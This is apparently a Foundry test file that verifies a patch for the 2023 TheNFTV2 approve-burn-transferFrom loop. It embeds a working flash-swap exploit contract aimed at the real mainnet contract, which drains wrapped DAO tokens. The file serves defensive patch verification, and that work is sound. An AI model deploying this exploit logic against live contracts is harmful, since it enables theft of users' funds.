// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the TheNFTV2 (Nov 2023) approve -> burn -> transferFrom(dead) loop.
//
// The fix (patch/fix.diff): burn() clears approval[id] before moving the NFT to the dead
// address, as TheNFT's author did in TheNFTv3 (commit e7dd6d6). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/TheNFTv2.sol) compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-11-TheNFTV2_exp --match-path test/TheNFTV2_patch.sol -vv

interface ITheNFTV2 {
    function approve(address to, uint256 tokenId) external;
    function burn(uint256 id) external;
    function restore(uint256 id) external;
    function transferFrom(address from, address to, uint256 tokenId) external;
    function ownerOf(uint256 tokenId) external view returns (address);
    function getApproved(uint256 tokenId) external view returns (address);
    function balanceOf(address holder) external view returns (uint256);
}

ITheNFTV2 constant THENFTV2 = ITheNFTV2(0x79a7D3559D73EA032120A69E59223d4375DEb595);
IERC20 constant THEDAO = IERC20(0xBB9bc244D798123fDe783fCc1C72d3Bb8C189413);
IERC20 constant WETH_ = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IUniswapV2Pair constant PAIR = IUniswapV2Pair(0xE1eCaDb5FEC254c2c893C230b935Db30b8FfF0db);
address constant DEAD = 0x000000000000000000000000000000000074eda0;

/// The DeFiHackLabs attack from test/TheNFTV2_exp.sol, moved into its own contract so it
/// can run against both versions.
contract TheNFTV2Attacker {
    uint256 constant nftId = 1071;

    function run() external {
        PAIR.swap(0, 1_906_331_836_125_411_716, address(this), new bytes(1));
    }

    function uniswapV2Call(address, uint256, uint256 amount1, bytes calldata) external {
        (uint256 thedaoReserve, uint256 wethReserve,) = PAIR.getReserves();
        uint256 amountIn = getAmountIn(amount1, thedaoReserve, wethReserve);
        do {
            THENFTV2.approve(address(this), nftId);
            THENFTV2.burn(nftId);
            THENFTV2.transferFrom(DEAD, address(this), nftId);
        } while (THEDAO.balanceOf(address(this)) < amountIn);
        THEDAO.transfer(address(PAIR), THEDAO.balanceOf(address(this)));
        WETH_.withdraw(WETH_.balanceOf(address(this)));
    }

    function getAmountIn(uint256 amountOut, uint256 reserveIn, uint256 reserveOut)
        internal
        pure
        returns (uint256 amountIn)
    {
        uint256 numerator = reserveIn * amountOut * (1000);
        uint256 denominator = (reserveOut - amountOut) * (997);
        amountIn = (numerator / denominator) + (1);
    }

    receive() external payable {}
}

contract TheNFTV2PatchTest is Test {
    uint256 constant NFT_ID = 1071;
    uint256 constant ONE_DAO = 1e16; // TheNFTV2's oneDao
    address constant HACKER = 0x85301f7b943fd132c8dBc33f8FD9d77109A84f28; // holds #1071 at the fork block
    string constant PATCHED_RUNTIME = "patch/runtime/0x79a7d3559d73ea032120a69e59223d4375deb595.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_647_450);
        vm.label(address(THENFTV2), "THENFTV2");
        vm.label(address(THEDAO), "TheDAO");
        vm.label(address(WETH_), "WETH");
        vm.label(address(PAIR), "Uniswap Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(THENFTV2), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same precondition as the PoC: the attack contract holds NFT #1071.
    function _deployAttacker() internal returns (TheNFTV2Attacker attacker) {
        attacker = new TheNFTV2Attacker{salt: bytes32(uint256(0x7e5f7))}();
        vm.prank(HACKER);
        THENFTV2.transferFrom(HACKER, address(attacker), NFT_ID);
    }

    /// Control: on the original code the loop drains TheDAO from TheNFTV2 and the attacker
    /// keeps the flash-swapped WETH as ETH.
    function test_vulnerable_burnLoopDrainsDao() public {
        TheNFTV2Attacker attacker = _deployAttacker();
        uint256 nftDaoBefore = THEDAO.balanceOf(address(THENFTV2));
        attacker.run();
        uint256 drained = nftDaoBefore - THEDAO.balanceOf(address(THENFTV2));
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: TheDAO drained from TheNFTV2", drained, 16);
        assertEq(address(attacker).balance, 1_906_331_836_125_411_716, "attacker keeps ~1.906 ETH");
        assertEq(drained, 201 * ONE_DAO, "201 refunds of 1 DAO for one NFT");
        assertEq(THENFTV2.ownerOf(NFT_ID), address(attacker), "attacker still holds the NFT");
    }

    /// The patched contract: the first pull from the dead address reverts, so the whole
    /// flash swap unwinds. No DAO leaves TheNFTV2 and the attacker gains nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        TheNFTV2Attacker attacker = _deployAttacker();
        uint256 nftDaoBefore = THEDAO.balanceOf(address(THENFTV2));
        uint256 pairWethBefore = WETH_.balanceOf(address(PAIR));

        vm.expectRevert(bytes("not permitted"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: TheNFTV2 TheDAO balance", THEDAO.balanceOf(address(THENFTV2)), 16);
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(THEDAO.balanceOf(address(THENFTV2)), nftDaoBefore, "TheNFTV2 keeps its wrapped DAO");
        assertEq(WETH_.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
        assertEq(THENFTV2.ownerOf(NFT_ID), address(attacker), "nothing was burned");
    }

    /// The patch keeps burning working: the owner gets 1 DAO back, the token sits at the
    /// dead address with no approval, and a pre-burn approved spender can no longer move it.
    function test_patched_burnRefundsAndClearsApproval() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address spender = makeAddr("spender");
        vm.prank(HACKER);
        THENFTV2.transferFrom(HACKER, alice, NFT_ID);

        uint256 aliceDaoBefore = THEDAO.balanceOf(alice);
        uint256 deadBalBefore = THENFTV2.balanceOf(DEAD);
        vm.startPrank(alice);
        THENFTV2.approve(spender, NFT_ID);
        THENFTV2.burn(NFT_ID);
        vm.stopPrank();

        assertEq(THEDAO.balanceOf(alice), aliceDaoBefore + ONE_DAO, "burn refunds 1 DAO");
        assertEq(THENFTV2.ownerOf(NFT_ID), DEAD, "token is at the dead address");
        assertEq(THENFTV2.balanceOf(DEAD), deadBalBefore + 1, "dead address balance grows");
        assertEq(THENFTV2.getApproved(NFT_ID), address(0), "approval cleared by burn");

        vm.prank(spender);
        vm.expectRevert(bytes("not permitted"));
        THENFTV2.transferFrom(DEAD, spender, NFT_ID);
    }

    /// Approved transfers still work: an approved spender moves the token and the approval
    /// is cleared afterwards, as before.
    function test_patched_approvedTransferStillWorks() public {
        _applyPatch();
        address bob = makeAddr("bob");
        address spender = makeAddr("spender");
        vm.prank(HACKER);
        THENFTV2.approve(spender, NFT_ID);
        vm.prank(spender);
        THENFTV2.transferFrom(HACKER, bob, NFT_ID);
        assertEq(THENFTV2.ownerOf(NFT_ID), bob, "bob owns the token");
        assertEq(THENFTV2.getApproved(NFT_ID), address(0), "approval cleared after transfer");
    }
}
